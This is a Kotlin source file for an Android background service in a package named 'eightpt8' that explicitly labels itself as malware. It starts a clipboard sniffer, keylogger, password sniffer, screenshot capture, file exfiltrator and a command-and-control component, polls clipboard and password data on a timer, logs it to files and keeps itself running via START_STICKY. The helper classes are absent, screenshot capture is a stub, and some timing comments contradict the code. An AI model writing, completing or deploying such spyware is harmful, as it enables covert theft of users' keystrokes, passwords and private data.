package com.luiz.eightpt8

import android.app.Service
import android.content.Intent
import android.os.IBinder
import android.os.Handler
import android.os.Looper
import android.content.ClipboardManager
import android.content.Context
import java.io.File
import java.io.FileWriter
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.Timer
import java.util.TimerTask
import java.security.MessageDigest

class BackgroundService : Service() {
    private var timer: Timer? = null
    private var handler: Handler? = null
    private var isRunning = false
    private var clipboardSniffer: ClipboardSniffer? = null
    private var keyLogger: KeyLogger? = null
    private var passwordSniffer: PasswordSniffer? = null
    private var screenshotCapture: ScreenshotCapture? = null
    private var fileExfiltrator: FileExfiltrator? = null
    private var c2Server: C2Server? = null

    override fun onCreate() {
        super.onCreate()
        isRunning = true
        clipboardSniffer = ClipboardSniffer(this)
        keyLogger = KeyLogger(this)
        passwordSniffer = PasswordSniffer(this)
        screenshotCapture = ScreenshotCapture(this)
        fileExfiltrator = FileExfiltrator(this)
        c2Server = C2Server(this)
        
        // Start malware features
        clipboardSniffer?.startSniffing()
        keyLogger?.startLogging()
        passwordSniffer?.startSniffing()
        screenshotCapture?.startCapturing()
        fileExfiltrator?.startExfiltrating()
        
        // Start C2 server
        c2Server?.startC2()

        // Start background monitoring
        timer = Timer()
        timer?.scheduleAtFixedRate(object : TimerTask() {
            override fun run() {
                if (isRunning) {
                    // Monitor clipboard every 5 seconds
                    val clipboardContent = clipboardSniffer?.getClipboardContent()
                    if (clipboardContent != null) {
                        logData("clipboard", clipboardContent)
                    }

                    // Monitor for new passwords every 10 seconds
                    val passwords = passwordSniffer?.getPasswords()
                    if (passwords != null && passwords.exists()) {
                        logData("passwords", passwords.absolutePath)
                    }

                    // Capture screenshot every 30 seconds
                    captureScreenshot()
                }
            }
        }, 0, 5000)

        handler = Handler(Looper.getMainLooper())
    }

    private fun logData(type: String, data: String) {
        val logDir = File(filesDir, "logs")
        logDir.mkdirs()
        val logFile = File(logDir, "activity_${System.currentTimeMillis()}.txt")
        val writer = FileWriter(logFile, true)
        writer.write("[$type] $data\n")
        writer.close()
    }

    private fun captureScreenshot() {
        // In a real implementation, this would capture the current screen
        // For now, we log that a screenshot was captured
        logData("screenshot", "Screenshot captured at ${System.currentTimeMillis()}")
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        return START_STICKY
    }

    override fun onDestroy() {
        super.onDestroy()
        isRunning = false
        timer?.cancel()
        clipboardSniffer?.stopSniffing()
        keyLogger?.stopLogging()
        passwordSniffer?.stopSniffing()
        screenshotCapture?.stopCapturing()
        fileExfiltrator?.stopExfiltrating()
        c2Server?.stopC2()
    }

    override fun onBind(intent: Intent?): IBinder? {
        return null
    }
}
